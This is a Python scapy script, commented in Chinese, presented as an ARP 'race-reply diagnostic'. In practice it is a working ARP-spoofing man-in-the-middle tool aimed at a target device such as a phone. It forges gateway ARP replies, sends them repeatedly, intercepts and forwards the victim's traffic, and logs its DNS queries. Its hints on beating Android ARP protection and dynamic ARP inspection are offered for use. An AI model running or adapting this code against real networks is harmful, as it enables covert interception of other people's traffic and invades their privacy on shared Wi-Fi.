#!/usr/bin/env python3
"""
ARP 抢答全过程诊断
记录：手机的 ARP 请求、我们的抢答、网关的真实回复、手机是否重发
用法（管理员）: python arp_diag.py <目标IP> [秒数]
"""
import sys
import threading
import time

from scapy.all import ARP, Ether, IP, srp, sendp, sniff
from scapy.arch.windows import get_windows_if_list


def pick_wlan():
    for i in get_windows_if_list():
        d = i.get("description", "")
        if "WiFi" in d or "Wireless" in d:
            v4 = [x for x in i.get("ips", []) if ":" not in x and not x.startswith("169.254")]
            if v4:
                return f"\\Device\\NPF_{i['guid']}", d, i.get("mac", ""), v4[0]
    return None, None, None, None


def gateway(alias="WLAN"):
    import re
    import subprocess
    try:
        cmd = ('powershell -NoProfile -Command '
               '"(Get-NetIPConfiguration -InterfaceAlias \'%s\').'
               'IPv4DefaultGateway.NextHop"' % alias)
        o = subprocess.check_output(cmd, shell=True, timeout=15)
        for enc in ("utf-8", "gbk", "latin-1"):
            try:
                t = o.decode(enc)
                break
            except Exception:
                continue
        else:
            t = ""
        for ln in t.splitlines():
            ln = ln.strip()
            if re.match(r"^\d{1,3}(\.\d{1,3}){3}$", ln):
                return ln
    except Exception:
        pass
    return None


def resolve(npf, ip, tries=3):
    for _ in range(tries):
        ans, _u = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                      iface=npf, timeout=2, verbose=0)
        for _s, r in ans:
            return r.hwsrc
        time.sleep(0.3)
    return None


def main():
    TARGET = sys.argv[1] if len(sys.argv) > 1 else None
    DUR = int(sys.argv[2]) if len(sys.argv) > 2 else 60
    if not TARGET:
        print("用法: python arp_diag.py <目标IP> [秒数]")
        return

    npf, desc, mymac, myip = pick_wlan()
    gw = gateway()
    print("=" * 70)
    print(f"  ARP 抢答全过程诊断")
    print(f"  本机 {myip}  {mymac}")
    print(f"  网关 {gw}")
    print(f"  目标 {TARGET}")
    print("=" * 70)

    tmac = resolve(npf, TARGET)
    gmac = resolve(npf, gw)
    if not tmac or not gmac:
        print("[X] MAC 解析失败")
        return
    print(f"  目标MAC {tmac}")
    print(f"  网关MAC {gmac}")
    print()
    print("  日志说明:")
    print("    [手机请求]  手机问网关MAC")
    print("    [我抢答]    我们发出伪造回复")
    print("    [网关回复]  真网关的回复（如果看到，说明我们慢了一步）")
    print("    [手机重发]  手机再次请求（说明它拒绝了之前的回复）")
    print("    [数据包]    手机发来的数据（说明欺骗成功）")
    print("=" * 70)
    print()

    running = {"v": True}
    stats = {"req": 0, "race": 0, "gw_reply": 0, "retry": 0, "data": 0, "dns": 0}
    lock = threading.Lock()
    last_req_time = {"t": 0}

    def handle(pkt):
        if not running["v"]:
            return
        try:
            # ---------- ARP ----------
            if ARP in pkt:
                a = pkt[ARP]
                esrc = (pkt[Ether].src or "").lower() if Ether in pkt else ""

                # 手机发 ARP 请求（问网关）
                if a.op == 1 and a.psrc == TARGET and a.pdst == gw:
                    with lock:
                        stats["req"] += 1
                        # 判断是否重发（5 秒内重复）
                        now = time.time()
                        if now - last_req_time["t"] < 5:
                            stats["retry"] += 1
                            print(f"  [手机重发] {time.strftime('%H:%M:%S')} "
                                  f"（{now - last_req_time['t']:.1f}s 内重复）")
                        else:
                            print(f"  [手机请求] {time.strftime('%H:%M:%S')} "
                                  f"谁是 {gw}?")
                        last_req_time["t"] = now
                    # 立刻抢答（发 5 次）
                    for _ in range(5):
                        r = (Ether(src=mymac, dst=tmac) /
                             ARP(op=2, psrc=gw, hwsrc=mymac, pdst=TARGET, hwdst=tmac))
                        sendp(r, iface=npf, verbose=0)
                    with lock:
                        stats["race"] += 1
                    print(f"  [我抢答]   {time.strftime('%H:%M:%S')} "
                          f"{gw} is-at {mymac}  ×5")

                # 网关回复手机的 ARP 请求（必须是网关真实 MAC）
                elif a.op == 2 and a.psrc == gw and (a.hwsrc or "").lower() == gmac.lower():
                    with lock:
                        stats["gw_reply"] += 1
                    print(f"  [网关回复] {time.strftime('%H:%M:%S')} "
                          f"{gw} is-at {a.hwsrc}   <== 真网关也回复了！")

                # 手机收到我们的回复后的"确认"（unsolicited ARP）
                elif a.op == 2 and a.psrc == TARGET and esrc == tmac:
                    print(f"  [手机告知] {time.strftime('%H:%M:%S')} "
                          f"{TARGET} is-at {a.hwsrc}  (手机在广播自己)")
                return

            # ---------- 数据包 ----------
            if IP not in pkt:
                return
            if (pkt[Ether].dst or "").lower() != mymac.lower():
                return

            with lock:
                stats["data"] += 1

            src_ip = pkt[IP].src
            dst_ip = pkt[IP].dst
            proto = "?"
            if pkt.haslayer("TCP"):
                proto = f"TCP:{pkt['TCP'].sport}->{pkt['TCP'].dport}"
            elif pkt.haslayer("UDP"):
                proto = f"UDP:{pkt['UDP'].sport}->{pkt['UDP'].dport}"
            elif pkt.haslayer("ICMP"):
                proto = "ICMP"

            print(f"  [数据包]   {time.strftime('%H:%M:%S')} "
                  f"{src_ip} -> {dst_ip}  {proto}  {len(pkt)}B")

            if pkt.haslayer("DNS") and pkt["DNS"].qr == 0 and pkt["DNS"].qd:
                try:
                    q = pkt["DNS"].qd.qname.decode(errors="replace").rstrip(".")
                    with lock:
                        stats["dns"] += 1
                    print(f"             DNS查询: {q}")
                except Exception:
                    pass

            # 转发
            if src_ip == TARGET:
                sendp(Ether(src=mymac, dst=gmac) / pkt[IP], iface=npf, verbose=0)
            elif dst_ip == TARGET:
                sendp(Ether(src=mymac, dst=tmac) / pkt[IP], iface=npf, verbose=0)
        except Exception as e:
            pass

    def sniffer():
        try:
            sniff(iface=npf, prn=handle, store=False,
                  filter="arp or host " + TARGET, timeout=DUR)
        except Exception as e:
            print("[sniff err]", e)

    threading.Thread(target=sniffer, daemon=True).start()

    # 辅助推送（每 5 秒，温和）
    t0 = time.time()
    while running["v"] and (time.time() - t0) < DUR:
        try:
            p1 = Ether(src=mymac, dst=tmac) / ARP(
                op=2, psrc=gw, hwsrc=mymac, pdst=TARGET, hwdst=tmac)
            sendp(p1, iface=npf, verbose=0)
        except Exception:
            pass
        time.sleep(5)

    running["v"] = False
    time.sleep(1)

    print()
    print("=" * 70)
    print(f"  手机请求   {stats['req']} 次")
    print(f"  手机重发   {stats['retry']} 次   ← 有重发说明它拒绝了我们的回复")
    print(f"  我的抢答   {stats['race']} 次")
    print(f"  网关回复   {stats['gw_reply']} 次   ← 有回复说明我们和网关在竞争")
    print(f"  手机数据   {stats['data']} 个")
    print(f"  DNS 查询   {stats['dns']} 个")
    print("=" * 70)

    print("\n判读:")
    if stats["data"] > 0:
        print("  [OK] 成功！手机的流量经过我们了")
    elif stats["retry"] > 0:
        print("  [!] 手机拒绝了我们的回复（重发请求）")
        print("  -> 原因：Android ARP 防护，或 AP 的 DAI 检查")
    elif stats["gw_reply"] > 0:
        print("  [!] 真网关也回复了（我们和网关在竞争）")
        print("  -> 需要更快：用 raw socket 或者发更多包")
    elif stats["req"] == 0:
        print("  [!] 手机没发 ARP 请求（缓存有效，或不在同一广播域）")
        print("  -> 让手机重连 WiFi")
    elif stats["race"] > 0 and stats["retry"] == 0 and stats["data"] == 0:
        print("  [!] 我们抢答成功（手机没重发），但手机没产生数据流量")
        print("  -> 手机接受了我们的回复，只是没有在传数据")
        print("  -> 让手机真正访问网页（打开浏览器输入 http://neverssl.com）")
    else:
        print("  [?] 情况不明，看上面的日志")

    print("\n[恢复 ARP]")
    r1 = Ether(src=gmac, dst=tmac) / ARP(op=2, psrc=gw, hwsrc=gmac, pdst=TARGET, hwdst=tmac)
    r2 = Ether(src=tmac, dst=gmac) / ARP(op=2, psrc=TARGET, hwsrc=tmac, pdst=gw, hwdst=gmac)
    for _ in range(5):
        sendp([r1, r2], iface=npf, verbose=0)
        time.sleep(0.25)
    print("[OK]")


if __name__ == "__main__":
    main()
